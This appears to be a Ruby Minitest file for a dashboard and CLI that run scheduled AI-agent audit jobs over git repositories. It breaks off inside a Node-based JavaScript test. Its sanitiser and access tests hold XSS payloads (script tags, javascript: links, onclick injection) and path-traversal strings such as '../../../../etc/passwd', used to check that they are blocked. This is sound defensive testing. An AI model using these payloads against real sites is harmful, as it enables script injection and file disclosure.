# frozen_string_literal: true

ENV["RACK_ENV"] = "test"

require "minitest/autorun"
require "minitest/mock"
require "rack/test"
require "tmpdir"
require "fileutils"
require "open3"
require "stringio"
require "timeout"
require "etc"
require "socket"
require_relative "../lib/audit_manager"
require_relative "../bin/ui"

class AuditManagerTest < Minitest::Test
  include Rack::Test::Methods

  def app
    @probe_app || AuditManager::DashboardApp
  end

  # The app only permits loopback Host headers (DNS-rebinding hardening);
  # drive requests as a local browser would instead of Rack::Test's
  # default example.org host.
  def default_host
    "127.0.0.1"
  end

  # Env keys that steer data-dir / locale / dry-run resolution. Web helpers
  # build Config without an explicit dir, so KLIM_DATA_DIR must point at the
  # temp dir or UI tests would read/write the developer's real data dir.
  ISOLATED_ENV_KEYS = %w[
    AUDIT_DATA_DIR KLIM_DATA_DIR KLIM_LANG AUDIT_DRY_RUN KLIM_NO_UPDATE_CHECK
    KLIM_INLINE_REPORT_MAX_BYTES KLIM_DRAFT_TIMEOUT_SEC
  ].freeze

  def setup
    @tmp_dir = Dir.mktmpdir("kilim-audit-test-")
    @data_dir = File.join(@tmp_dir, "data")
    @repo_dir = File.join(@tmp_dir, "sample_repo")
    FileUtils.mkdir_p(@repo_dir)
    init_temp_git_repo(@repo_dir)

    @prev_env = ISOLATED_ENV_KEYS.to_h { |key| [key, ENV[key]] }
    @prev_locale = Thread.current[:klim_locale]
    ENV["AUDIT_DATA_DIR"] = @data_dir
    ENV["KLIM_DATA_DIR"] = @data_dir
    ENV["KLIM_NO_UPDATE_CHECK"] = "1"
    ENV.delete("KLIM_LANG")
    ENV.delete("AUDIT_DRY_RUN")
    ENV.delete("KLIM_INLINE_REPORT_MAX_BYTES")
    ENV.delete("KLIM_DRAFT_TIMEOUT_SEC")
    @probe_app = nil
    Thread.current[:klim_locale] = nil
    @config = AuditManager::Config.new(data_dir: @data_dir)
    @config.bootstrap!

    # Unsafe requests must carry a trusted Origin now that CSRF validation
    # fails closed; drive web tests as a same-origin browser would.
    header "Origin", "http://127.0.0.1"
  end

  def teardown
    ISOLATED_ENV_KEYS.each do |key|
      @prev_env[key].nil? ? ENV.delete(key) : ENV[key] = @prev_env[key]
    end
    Thread.current[:klim_locale] = @prev_locale
    @probe_app = nil
    FileUtils.rm_rf(@tmp_dir)
  end

  def test_bootstrap_initializes_empty_stores_and_requires_explicit_prompt
    assert_path_exists @config.jobs_file
    job_store = AuditManager::JobStore.new(@config)
    assert_empty job_store.all

    prompt_store = AuditManager::PromptStore.new(@config)
    assert_path_exists @config.prompts_file
    assert_empty prompt_store.all

    err = assert_raises(AuditManager::ValidationError) do
      job_store.save({
                       "id" => "missing-prompt-job",
                       "name" => "Missing Prompt Job",
                       "repo_dir" => @repo_dir,
                       "source_type" => "prompt",
                       "audit_prompt" => "   ",
                       "timeout_sec" => 60
                     })
    end
    assert_includes err.message, "audit_prompt is empty"
  end

  def test_job_store_saves_inline_and_file_jobs_with_validation
    store = AuditManager::JobStore.new(@config)

    inline_job = store.save(
      {
        "id" => "proj-inline",
        "name" => "Inline Test",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "agy_bin" => "agy",
        "audit_prompt" => "Check repo",
        "source_type" => "inline",
        "timeout_sec" => "60",
        "cron_expr" => "*/30 * * * *"
      },
      inline_script: "#!/usr/bin/env bash\necho '# Inline OK'\n",
      creating: true
    )

    assert_equal "inline", inline_job["source_type"]
    assert_equal "agy", inline_job["agent_bin"]
    refute inline_job.key?("agy_bin"), "saved jobs must not emit legacy agy_bin key"
    assert_path_exists inline_job["script_path"]
    assert File.executable?(inline_job["script_path"]) unless AuditManager::Platform.windows?
    assert_includes store.read_inline_script("proj-inline"), "Inline OK"

    ext_script = File.join(@tmp_dir, "ext.sh")
    File.write(ext_script, "#!/usr/bin/env bash\necho '# File OK'\n")
    File.chmod(0o755, ext_script)

    file_job = store.save(
      {
        "id" => "proj-file",
        "name" => "File Test",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "source_type" => "file",
        "script_path" => ext_script,
        "timeout_sec" => "60"
      },
      creating: true
    )

    assert_equal "file", file_job["source_type"]
    assert_equal ext_script, file_job["script_path"]

    assert_raises(AuditManager::ValidationError) do
      store.save({ "id" => "../bad", "name" => "Bad", "repo_dir" => @repo_dir, "source_type" => "file", "script_path" => ext_script, "timeout_sec" => "30" }, creating: true)
    end
  end

  def test_markdown_renderer_renders_gfm_and_neutralizes_xss
    md = <<~MD
      # Baslik

      | Sutun A | Sutun B |
      |---|---|
      | 1 | 2 |

      <script>alert("xss")</script>
      [kotu](javascript:alert(1))
    MD

    html = AuditManager::MarkdownRenderer.render(md)
    assert_includes html, "<h1"
    assert_includes html, "<table>"
    refute_includes html, "<script>"
    refute_includes html, "javascript:alert"
  end

  def test_runner_executes_job_records_history_git_info_and_reports
    store = AuditManager::JobStore.new(@config)
    inline_script = if AuditManager::Platform.windows?
                      "Write-Output '# Audit OK'\n[Console]::Error.WriteLine('minor warning')\n"
                    else
                      "#!/usr/bin/env bash\necho '# Audit OK'\necho 'minor warning' >&2\n"
                    end
    store.save(
      {
        "id" => "ok-job",
        "name" => "OK Job",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "source_type" => "inline",
        "timeout_sec" => "30"
      },
      inline_script: inline_script,
      creating: true
    )

    # Make repo dirty with an untracked file
    File.write(File.join(@repo_dir, "untracked.txt"), "dirty\n")

    runner = AuditManager::Runner.new(config: @config)
    rec = runner.run_job("ok-job")

    assert_equal "ok", rec["status"]
    assert_equal 0, rec["exit_code"]
    assert_equal true, rec["dirty_tree"]
    refute_nil rec.dig("commit", "hash")
    assert_equal "Initial commit", rec.dig("commit", "message")
    assert File.file?(rec["report_file"])
    assert_includes File.read(rec["report_file"]), "# Audit OK"

    latest = File.join(@config.reports_dir, "latest-ok-job.md")
    assert File.symlink?(latest) unless AuditManager::Platform.windows?

    err_log = rec["report_file"].sub(/\.md\z/, ".err.log")
    assert File.file?(err_log)
    assert_includes File.read(err_log), "minor warning"

    history = AuditManager::HistoryStore.new(@config).all
    assert_equal 1, history.size
    assert_equal rec["run_id"], history.first["run_id"]
  end

  def test_runner_handles_timeout_and_flock_skipped_locked
    store = AuditManager::JobStore.new(@config)
    store.save(
      {
        "id" => "slow-job",
        "name" => "Slow Job",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "source_type" => "inline",
        "timeout_sec" => "1"
      },
      inline_script: "#!/usr/bin/env bash\nsleep 10\necho 'never'\n",
      creating: true
    )

    runner = AuditManager::Runner.new(config: @config)
    timeout_rec = runner.run_job("slow-job")
    assert_equal "timeout", timeout_rec["status"]
    assert_nil timeout_rec["exit_code"]

    # Hold exclusive flock to simulate concurrent run
    lock_path = File.join(@config.locks_dir, "slow-job.lock")
    File.open(lock_path, File::RDWR | File::CREAT, 0o644) do |f|
      assert f.flock(File::LOCK_EX | File::LOCK_NB)
      skipped_rec = runner.run_job("slow-job")
      assert_equal "skipped_locked", skipped_rec["status"]
      assert_nil skipped_rec["report_file"]
      f.flock(File::LOCK_UN)
    end
  end

  def test_ui_dashboard_crud_reports_and_path_traversal_protection
    get "/"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "Klim · Multi-Repo Jobs"
    assert_includes last_response.body, 'class="skip-link"'
    assert_includes last_response.body, 'aria-current="page"'
    assert_includes last_response.body, "<h1>Multi-Repo Job Dashboard</h1>"

    get "/health"
    assert_equal 200, last_response.status

    get "/api/status"
    assert_equal 200, last_response.status
    status_json = JSON.parse(last_response.body)
    assert_equal [], status_json["running_job_ids"]
    assert_equal 0, status_json["total_runs"]

    # Create inline job via form
    post "/jobs", {
      "id" => "ui-inline",
      "name" => "UI Inline Job",
      "enabled" => "true",
      "repo_dir" => @repo_dir,
      "agy_bin" => "agy",
      "audit_prompt" => "Prompt",
      "source_type" => "inline",
      "inline_script" => "#!/usr/bin/env bash\necho '# UI Report'\n",
      "timeout_sec" => "30",
      "cron_expr" => "0 3 * * *"
    }
    assert_equal 302, last_response.status

    # Edit form reloads inline script
    get "/jobs/ui-inline/edit"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "# UI Report"

    # Run job via runner and view report HTML & raw
    rec = AuditManager::Runner.new(config: @config).run_job("ui-inline")
    get "/reports", { "file" => rec["report_file"] }
    assert_equal 200, last_response.status
    assert_includes last_response.body, "<h1"

    get "/reports", { "file" => rec["report_file"], "view" => "raw" }
    assert_equal 200, last_response.status
    assert_equal "text/plain; charset=utf-8", last_response.content_type
    assert_includes last_response.body, "# UI Report"

    # Path traversal blocked
    get "/reports", { "file" => "../../../../etc/passwd" }
    assert_equal 403, last_response.status

    # Delete job
    post "/jobs/ui-inline/delete"
    assert_equal 302, last_response.status
  end

  def test_ui_toggle_run_all_filters_cron_preview_and_logs
    create_sample_job("sample-local-audit")

    # Toggle sample-local-audit off -> run-all should redirect with error
    post "/jobs/sample-local-audit/toggle"
    assert_equal 302, last_response.status
    refute AuditManager::JobStore.new(@config).find("sample-local-audit")["enabled"]

    post "/jobs/run-all"
    assert_equal 302, last_response.status
    assert_includes last_response.location, "error="

    # Add a fast inline job with stderr and run it
    store = AuditManager::JobStore.new(@config)
    inline_script = if AuditManager::Platform.windows?
                      "Write-Output '# Filter OK'\n[Console]::Error.WriteLine('warn line')\n"
                    else
                      "#!/usr/bin/env bash\necho '# Filter OK'\necho 'warn line' >&2\n"
                    end
    store.save(
      {
        "id" => "filter-job",
        "name" => "Filter Test Job",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "source_type" => "inline",
        "timeout_sec" => "30"
      },
      inline_script: inline_script,
      creating: true
    )

    AuditManager::Runner.new(config: @config).run_job("filter-job")

    # Dashboard shows latest report link, stderr link, and filters work
    get "/", { "job_id" => "filter-job", "status" => "ok" }
    assert_equal 200, last_response.status
    assert_includes last_response.body, "Latest Report"
    assert_includes last_response.body, "stderr"
    assert_includes last_response.body, "Filter Test Job"

    get "/", { "job_id" => "filter-job", "status" => "timeout" }
    assert_equal 200, last_response.status
    assert_includes last_response.body, "No matching runs found"

    # Running indicator when lock is held + /api/status reports running job
    lock_path = File.join(@config.locks_dir, "filter-job.lock")
    File.open(lock_path, File::RDWR | File::CREAT, 0o644) do |f|
      assert f.flock(File::LOCK_EX | File::LOCK_NB)
      get "/"
      assert_equal 200, last_response.status
      assert_includes last_response.body, "Running"
      assert_includes last_response.body, "live-poll-banner"

      get "/api/status"
      assert_equal 200, last_response.status
      assert_includes JSON.parse(last_response.body)["running_job_ids"], "filter-job"
      f.flock(File::LOCK_UN)
    end

    # Cron preview page renders without touching user's scheduler
    get "/cron"
    assert_equal 200, last_response.status
    expected_preview = AuditManager::Platform.windows? ? "schtasks /Create" : "BEGIN KLIM MANAGED BLOCK"
    assert_includes last_response.body, expected_preview

    # Logs page, clear allowed log, reject unknown/traversal key
    File.write(File.join(@config.logs_dir, "ui-spawn.log"), "sample spawn output\n")
    get "/logs"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "sample spawn output"

    post "/logs/ui-spawn/clear"
    assert_equal 302, last_response.status
    assert_equal "", File.read(File.join(@config.logs_dir, "ui-spawn.log"))

    post "/logs/..%2Fjobs.json/clear"
    assert_equal 404, last_response.status
  end

  def test_ui_script_library_crud_syntax_check_and_repo_inspector
    # List scripts page (empty initially because default job is prompt-only)
    get "/scripts"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "Script Library"

    # Reject broken bash syntax on create
    post "/scripts", {
      "name" => "broken-script",
      "content" => "#!/usr/bin/env bash\nif true; then\n  echo missing fi\n"
    }
    assert_equal 422, last_response.status
    assert_includes last_response.body, "syntax check failed"

    # Create valid script via Web UI
    post "/scripts", {
      "name" => "my-custom-audit",
      "content" => "#!/usr/bin/env bash\necho '# Custom Script v1'\n"
    }
    assert_equal 302, last_response.status
    ext = @config.default_script_ext
    created_path = File.join(@config.scripts_dir, "my-custom-audit#{ext}")
    assert_path_exists created_path
    assert File.executable?(created_path) unless AuditManager::Platform.windows?

    # Edit script via Web UI
    get "/scripts/my-custom-audit/edit"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "Custom Script v1"

    post "/scripts/my-custom-audit", {
      "content" => "#!/usr/bin/env bash\necho '# Custom Script v2'\n"
    }
    assert_equal 302, last_response.status
    assert_includes File.read(created_path), "Custom Script v2"

    # Job form lists saved scripts for file-mode selection
    get "/jobs/new"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "my-custom-audit#{ext}"

    # Syntax check API
    post "/api/script-check", { "content" => "#!/usr/bin/env bash\necho ok\n" }
    assert_equal 200, last_response.status
    assert_equal true, JSON.parse(last_response.body)["ok"]

    post "/api/script-check", { "content" => "#!/usr/bin/env bash\nif [ 1 = 1 ]; then\n" }
    assert_equal 200, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]

    # Repo inspector API (configured git repo vs non-existent path)
    create_sample_job
    post "/api/repo-inspect", { "path" => @repo_dir }
    assert_equal 200, last_response.status
    repo_json = JSON.parse(last_response.body)
    assert_equal true, repo_json["exists"]
    assert_equal true, repo_json["is_git_repo"]
    refute_nil repo_json["branch"]

    post "/api/repo-inspect", { "path" => File.join(@tmp_dir, "does-not-exist") }
    assert_equal 200, last_response.status
    missing_json = JSON.parse(last_response.body)
    assert_equal false, missing_json["exists"]

    # Delete script via Web UI
    post "/scripts/my-custom-audit/delete"
    assert_equal 302, last_response.status
    refute_path_exists created_path
  end

  def test_multi_agent_profiles_agy_flag_fix_and_runner_dispatch
    refute_includes @config.default_inline_script, "-p --disable-slash-commands"
    expected_flag = AuditManager::Platform.windows? ? "-p=$FullPrompt" : "-p=${FULL_PROMPT}"
    assert_includes @config.default_inline_script, expected_flag

    get "/api/agents"
    assert_equal 200, last_response.status
    agents = JSON.parse(last_response.body)
    ids = agents.map { |a| a["id"] }
    assert_equal %w[agy claude codex opencode gemini custom], ids

    skip "executable fake-agent.sh dispatch requires POSIX" if AuditManager::Platform.windows?

    # Create a fake agent binary that echoes received argv lines as Markdown
    fake_bin = File.join(@tmp_dir, "fake-agent.sh")
    File.write(fake_bin, <<~'SH')
      #!/usr/bin/env bash
      printf '# Fake Agent Output\n'
      for arg in "$@"; do
        printf 'ARG:%s\n' "$arg"
      done
    SH
    File.chmod(0o755, fake_bin)

    store = AuditManager::JobStore.new(@config)
    runner = AuditManager::Runner.new(config: @config)

    {
      "agy" => ["--disable-slash-commands", "--model", "m1", "-p="],
      "claude" => ["--model", "m1", "-p"],
      "codex" => ["exec", "-s", "read-only", "--model", "m1"],
      "opencode" => ["run", "--model", "m1"],
      "gemini" => ["--model", "m1", "-p"],
      "custom" => ["--extra"]
    }.each do |agent_type, expected_tokens|
      store.save(
        {
          "id" => "agent-#{agent_type}",
          "name" => "Agent #{agent_type}",
          "enabled" => true,
          "repo_dir" => @repo_dir,
          "agent_type" => agent_type,
          "agent_bin" => fake_bin,
          "agent_model" => agent_type == "custom" ? "" : "m1",
          "agent_args" => agent_type == "custom" ? "--extra" : "",
          "source_type" => "inline",
          "timeout_sec" => "30"
        },
        inline_script: @config.default_inline_script,
        creating: true
      )

      rec = runner.run_job("agent-#{agent_type}")
      assert_equal "ok", rec["status"], "Expected ok for #{agent_type}"
      assert_equal agent_type, rec["agent_type"]
      report = File.read(rec["report_file"])
      expected_tokens.each do |tok|
        assert_includes report, "ARG:#{tok}", "Expected #{tok} for #{agent_type}"
      end
    end

    # Reject unknown agent_type via Web UI
    post "/jobs", {
      "id" => "bad-agent",
      "name" => "Bad Agent",
      "repo_dir" => @repo_dir,
      "agent_type" => "unknown_cli",
      "source_type" => "inline",
      "inline_script" => "#!/usr/bin/env bash\necho ok\n",
      "timeout_sec" => "30"
    }
    assert_equal 422, last_response.status
    # The 422 re-render preserves the submitted source_type selection:
    # inline panel visible, file panel hidden server-side (no JS flash).
    assert_includes last_response.body, 'class="source-panel" id="inline-script-group"'
    assert_includes last_response.body, 'class="source-panel is-hidden" id="file-script-group"'
  end

  def test_ui_prompt_library_crud_and_job_form_integration
    # Prompt library starts empty (no built-in prompts seeded)
    get "/prompts"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "No prompts saved yet"

    # Reject empty content
    post "/prompts", { "id" => "empty-p", "title" => "Empty", "content" => "   " }
    assert_equal 422, last_response.status

    # Create a custom prompt
    post "/prompts", {
      "id" => "pr-review-checklist",
      "title" => "PR İnceleme Listesi",
      "description" => "Değişiklikleri test ve güvenlik açısından gözden geçirir.",
      "content" => "# PR İnceleme\nSon değişiklikleri salt-okunur incele.\n"
    }
    assert_equal 302, last_response.status

    # Edit prompt
    get "/prompts/pr-review-checklist/edit"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "PR İnceleme Listesi"

    post "/prompts/pr-review-checklist", {
      "title" => "PR İnceleme Listesi v2",
      "description" => "Güncellenmiş açıklama",
      "content" => "# PR İnceleme v2\nDetaylı kontrol yap.\n"
    }
    assert_equal 302, last_response.status

    # API returns created prompt
    get "/api/prompts"
    assert_equal 200, last_response.status
    api_ids = JSON.parse(last_response.body).map { |p| p["id"] }
    assert_includes api_ids, "pr-review-checklist"

    # Job form lists the new prompt and pre-fills via ?prompt_id=
    get "/jobs/new", { "prompt_id" => "pr-review-checklist" }
    assert_equal 200, last_response.status
    assert_includes last_response.body, "PR İnceleme Listesi v2"
    assert_includes last_response.body, "# PR İnceleme v2"

    # Delete prompt
    post "/prompts/pr-review-checklist/delete"
    assert_equal 302, last_response.status
    assert_nil AuditManager::PromptStore.new(@config).find("pr-review-checklist")
  end

  def test_prompt_only_source_type_uses_default_runner_without_creating_script_file
    post "/jobs", {
      "id" => "prompt-only-job",
      "name" => "Prompt Only Job",
      "enabled" => "true",
      "repo_dir" => @repo_dir,
      "agent_type" => "agy",
      "audit_prompt" => "Sadece prompt ile calis",
      "source_type" => "prompt",
      "timeout_sec" => "30"
    }
    assert_equal 302, last_response.status

    job = AuditManager::JobStore.new(@config).find("prompt-only-job")
    assert_equal "prompt", job["source_type"]
    assert_nil job["script_path"]
    refute_path_exists File.join(@config.scripts_dir, "prompt-only-job.sh")

    prev_dry = ENV["AUDIT_DRY_RUN"]
    ENV["AUDIT_DRY_RUN"] = "1"
    begin
      rec = AuditManager::Runner.new(config: @config).run_job("prompt-only-job")
      assert_equal "ok", rec["status"]
      assert_equal "prompt", rec["source_type"]
      assert_includes File.read(rec["report_file"]), "Dry-Run Report"
    ensure
      prev_dry.nil? ? ENV.delete("AUDIT_DRY_RUN") : ENV["AUDIT_DRY_RUN"] = prev_dry
    end
  end

  def test_headless_cli_commands_and_json_output
    # Create a prompt via CLI
    code, out, err = run_cli(["prompts", "create", "--id", "cli-prompt", "--title", "CLI Prompt", "--content", "Check repo", "--json"])
    assert_equal 0, code, err
    assert_equal "cli-prompt", JSON.parse(out)["id"]

    # Create a job using that prompt via CLI
    code, out, err = run_cli([
                               "jobs", "create",
                               "--id", "cli-job",
                               "--name", "CLI Headless Job",
                               "--repo", @repo_dir,
                               "--agent", "codex",
                               "--prompt-id", "cli-prompt",
                               "--json"
                             ])
    assert_equal 0, code, err
    created = JSON.parse(out)
    assert_equal "cli-job", created["id"]
    assert_equal "codex", created["agent_type"]
    assert_equal "prompt", created["source_type"]
    assert_equal "Check repo\n", created["audit_prompt"]

    # List and show jobs
    code, out, _err = run_cli(["jobs", "list", "--json"])
    assert_equal 0, code
    assert_includes JSON.parse(out).map { |j| j["id"] }, "cli-job"

    code, out, _err = run_cli(["jobs", "show", "cli-job", "--json"])
    assert_equal 0, code
    assert_equal "CLI Headless Job", JSON.parse(out)["name"]

    # Disable and re-enable job
    code, _out, _err = run_cli(["jobs", "disable", "cli-job"])
    assert_equal 0, code
    assert_equal false, AuditManager::JobStore.new(@config).find("cli-job")["enabled"]

    code, _out, _err = run_cli(["jobs", "enable", "cli-job"])
    assert_equal 0, code
    assert_equal true, AuditManager::JobStore.new(@config).find("cli-job")["enabled"]

    # Dry-run single job via CLI
    code, out, err = run_cli(["run", "cli-job", "--dry-run", "--json"])
    assert_equal 0, code, err
    run_res = JSON.parse(out.lines.first)
    assert_equal "ok", run_res["status"]
    assert_equal "cli-job", run_res["job_id"]

    # Status, history, reports, agents
    code, out, _err = run_cli(["status", "--json"])
    assert_equal 0, code
    assert_equal 1, JSON.parse(out)["summary"]["total"]

    code, out, _err = run_cli(["history", "--job", "cli-job", "--json"])
    assert_equal 0, code
    assert_equal 1, JSON.parse(out).size

    code, out, _err = run_cli(["reports", "cli-job", "--path"])
    assert_equal 0, code
    assert_path_exists out.strip

    code, out, _err = run_cli(["reports", "cli-job"])
    assert_equal 0, code
    assert_includes out, "Dry-Run Report"

    code, out, _err = run_cli(["agents", "--json"])
    assert_equal 0, code
    assert_equal(%w[agy claude codex opencode gemini custom], JSON.parse(out).map { |a| a["id"] })

    # Delete job & prompt via CLI
    code, _out, _err = run_cli(["jobs", "delete", "cli-job"])
    assert_equal 0, code
    assert_nil AuditManager::JobStore.new(@config).find("cli-job")

    code, _out, _err = run_cli(["prompts", "delete", "cli-prompt"])
    assert_equal 0, code
    assert_nil AuditManager::PromptStore.new(@config).find("cli-prompt")
  end

  def test_cli_json_flags_and_positional_argument_guards
    create_sample_job("json-job")
    AuditManager::PromptStore.new(@config).save({ "id" => "json-prompt", "title" => "JSON Prompt", "content" => "Check repo" })

    code, out, err = run_cli(["jobs", "delete", "json-job", "--json"])
    assert_equal 0, code, err
    assert_equal true, JSON.parse(out)["deleted"]
    assert_equal "json-job", JSON.parse(out)["job_id"]
    assert_nil AuditManager::JobStore.new(@config).find("json-job")

    create_sample_job("json-job")
    code, out, err = run_cli(["jobs", "enable", "json-job", "--json"])
    assert_equal 0, code, err
    assert_equal true, JSON.parse(out)["enabled"]
    assert_equal "json-job", JSON.parse(out)["id"]

    code, out, err = run_cli(["jobs", "disable", "json-job", "--json"])
    assert_equal 0, code, err
    assert_equal false, JSON.parse(out)["enabled"]

    code, out, err = run_cli(["prompts", "delete", "--json", "json-prompt"])
    assert_equal 0, code, err
    assert_equal true, JSON.parse(out)["deleted"]
    assert_equal "json-prompt", JSON.parse(out)["prompt_id"]

    AuditManager::PromptStore.new(@config).save({ "id" => "json-prompt", "title" => "JSON Prompt", "content" => "Check repo" })
    code, out, err = run_cli(["prompts", "delete", "json-prompt", "--json"])
    assert_equal 0, code, err
    assert_equal "json-prompt", JSON.parse(out)["prompt_id"]

    [%w[jobs show json-job EXTRA --json], %w[prompts show json-prompt EXTRA --json],
     %w[jobs delete json-job EXTRA], %w[prompts delete json-prompt EXTRA]].each do |argv|
      code, _out, err = run_cli(argv)
      assert_equal 2, code, argv.inspect
      assert_includes err, "Unexpected arguments"
    end

    code, out, err = run_cli(["chains", "runs", "missing-chain", "--json"])
    assert_equal 2, code, err
    assert_includes err, "missing-chain"
    assert_empty out
  end

  def test_markdown_renderer_sanitizes_footnotes_and_abbreviation_ials
    footnote_html = AuditManager::MarkdownRenderer.render(
      "x[^1] y[^2]\n\n[^1]: <script>alert(1)</script>\n\n[^2]: [bad](javascript:alert(1)) [data](data:text/html,x) [vb](vbscript:msgbox(1))\n"
    )
    refute_includes footnote_html, "<script>"
    refute_includes footnote_html, "</script>"
    %w[javascript: data: vbscript:].each { |scheme| refute_includes footnote_html, scheme }

    abbrev_html = AuditManager::MarkdownRenderer.render("ABBR\n\n*[ABBR]: x\n{: onclick=\"alert(1)\"\n}\n")
    refute_includes abbrev_html, "onclick"
    refute_includes abbrev_html, "alert(1)"
    assert_includes abbrev_html, "<abbr"
  end

  def test_repo_inspect_rejects_ancestors_but_allows_configured_roots_and_descendants
    parent = File.join(@tmp_dir, "parent")
    nested_repo = File.join(parent, "repo")
    sibling = File.join(@tmp_dir, "sibling")
    FileUtils.mkdir_p(nested_repo)
    FileUtils.mkdir_p(sibling)
    init_temp_git_repo(nested_repo)
    init_temp_git_repo(parent)
    init_temp_git_repo(sibling)
    create_sample_job("nested-repo-job", repo_dir: nested_repo)

    post "/api/repo-inspect", { "path" => parent }
    assert_equal 403, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]

    post "/api/repo-inspect", { "path" => sibling }
    assert_equal 403, last_response.status

    post "/api/repo-inspect", { "path" => nested_repo }
    assert_equal 200, last_response.status
    assert_equal true, JSON.parse(last_response.body)["is_git_repo"]

    descendant = File.join(nested_repo, "subdir")
    FileUtils.mkdir_p(descendant)
    post "/api/repo-inspect", { "path" => descendant }
    assert_equal 200, last_response.status

    # A sibling directory sharing a string prefix with the root must not be
    # mistaken for a descendant.
    prefix_sibling = "#{nested_repo}-other"
    FileUtils.mkdir_p(prefix_sibling)
    post "/api/repo-inspect", { "path" => prefix_sibling }
    assert_equal 403, last_response.status
  end

  def test_api_jobs_accept_write_mode_suggestions_with_explicit_consent
    suggested = {
      "jobs" => [{
        "id" => "suggested-write",
        "name" => "Suggested Write Job",
        "repo_dir" => @repo_dir,
        "workspace_mode" => "worktree_write",
        "source_type" => "prompt",
        "audit_prompt" => "Review and fix",
        "timeout_sec" => 60
      }]
    }

    post_json = lambda do |payload|
      post "/api/jobs", JSON.generate(payload), { "CONTENT_TYPE" => "application/json" }
    end

    post_json.call(suggested)
    assert_equal 422, last_response.status
    assert_includes JSON.parse(last_response.body)["errors"].first, "confirm_workspace_mode=1"

    post_json.call(suggested.merge("confirm_workspace_mode" => "1"))
    assert_equal 201, last_response.status
    created = JSON.parse(last_response.body)["created"]
    created_ids = created.map { |job| job["id"] }
    assert_equal ["suggested-write"], created_ids
    assert_equal "worktree_write", AuditManager::JobStore.new(@config).find("suggested-write")["workspace_mode"]
  end

  def test_app_js_job_creation_flows_send_consent_and_seed_clone_slug
    skip "node is required to test public/app.js" unless host_tool_available?("node")

    app_js = File.read(File.expand_path("../public/app.js", __dir__))
    validity_start = app_js.index("  function clearFieldValidity(field, notify) {")
    validity_end = app_js.index("  // 1. Format <time data-iso=", validity_start)
    slug_start = app_js.index("    // Auto-slug: name -> id while creating")
    slug_end = app_js.index("    var agentTypeSel = document.getElementById(\"agent_type\");")
    create_start = app_js.index("    function createSuggestedJobs() {")
    create_end = app_js.index("    // Delegation covers rows cloned from the template")
    assert validity_start && validity_end && validity_start < validity_end, "clearFieldValidity not found"
    assert slug_start && slug_end && slug_start < slug_end, "auto-slug block not found"
    assert create_start && create_end && create_start < create_end, "createSuggestedJobs block not found"

    validity_code = app_js[validity_start...validity_end]
    slug_code = app_js[slug_start...slug_end]
    create_code = app_js[create_start...create_end]

    Dir.mktmpdir("klim-js-job-flows-") do |dir|
      harness_path = File.join(dir, "harness.js")
      File.write(harness_path, <<~JS)
        var validityCode = process.argv[2];
        var slugCode = process.argv[3];
        var createCode = process.argv[4];
        var mode = process.argv[5];
        var captured = { options: [], steps: null, body: null, status: null, statusClass: null };

        global.Event = function (type) { this.type = type; };
        eval(validityCode);

        function makeField(id, value) {
          return {
            id: id, value: value, readOnly: false, checked: false,
            customValidity: "not-cleared", listeners: {},
            setCustomValidity: function (msg) { this.customValidity = msg; },
            addEventListener: function (event, fn) { this.listeners[event] = fn; },
            dispatchEvent: function (e) {
              if (this.listeners[e.type]) this.listeners[e.type](e);
              return true;
            }
          };
        }

        var nameInput = makeField("name", "My Job (Copy)");
        var idInput = makeField("id", "");
        var form = { getAttribute: function () { return "true"; } };
        global.document = { getElementById: function (id) {
          if (id === "name") return nameInput;
          if (id === "id") return idInput;
          return null;
        } };
        global.window = { klimSlugify: function (text) {
          return String(text || "").toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-+|-+$/g, "");
        } };
        var idFromAi = false;
        eval(slugCode);

        if (mode === "slug") {
          var seeded = { id: idInput.value, validity: idInput.customValidity,
                         listeners: Object.keys(idInput.listeners) };
          // Subsequent name edits must keep updating the auto-generated slug.
          nameInput.value = "My Job";
          nameInput.dispatchEvent(new Event("input"));
          seeded.afterNameEdit = idInput.value;
          // A deliberate edit to the id must stop auto-slug updates.
          idInput.value = "custom-id";
          idInput.dispatchEvent(new Event("input"));
          nameInput.value = "Another Job";
          nameInput.dispatchEvent(new Event("input"));
          seeded.afterManualId = idInput.value;
          process.stdout.write(JSON.stringify(seeded));
        } else {
          var panel = { getAttribute: function () { return "Created jobs: %{jobs}"; } };
          var btn = { textContent: "Create jobs", disabled: false };
          var box = { hidden: false };
          var statusEl = { hidden: true, className: "", textContent: "" };
          global.document = { getElementById: function (id) {
            return { "ai-draft-panel": panel, "ai-draft-status": statusEl,
                     "ai-create-jobs-btn": btn, "ai-draft-suggested": box }[id] || null;
          } };
          var pendingSuggestedJobs = [{ id: "suggested-write", workspace_mode: "worktree_write" }];
          var pendingPlannedSteps = ["suggested-write"];
          global.appendJobOption = function (job) { captured.options.push(job.id); };
          global.setSteps = function (steps) { captured.steps = steps; };
          global.fetch = function (url, opts) {
            captured.body = JSON.parse(opts.body);
            var payload = mode === "partial"
              ? { ok: false, created: [{ id: "saved-one" }], errors: ["one failed"] }
              : { ok: true, created: [{ id: "suggested-write" }], errors: [] };
            return Promise.resolve({ ok: mode !== "partial", json: function () { return Promise.resolve(payload); } });
          };
          eval(createCode);
          process.on("exit", function () {
            captured.status = statusEl.textContent;
            captured.statusClass = statusEl.className;
            process.stdout.write(JSON.stringify(captured));
          });
          // Trigger via the delegation-free binding installed below.
          triggerCreate();
        }

        function triggerCreate() {
          // The eval'd function declaration is visible in this scope.
          createSuggestedJobs();
        }
      JS
      slug_out, slug_err, slug_status = Open3.capture3("node", harness_path, validity_code, slug_code, create_code, "slug")
      assert_predicate slug_status, :success?, "node harness failed: #{slug_err}"
      slug_result = JSON.parse(slug_out)
      assert_equal "my-job-copy", slug_result["id"]
      assert_equal "", slug_result["validity"], "seeding a clone slug must clear custom validity"
      assert_includes slug_result["listeners"], "input"
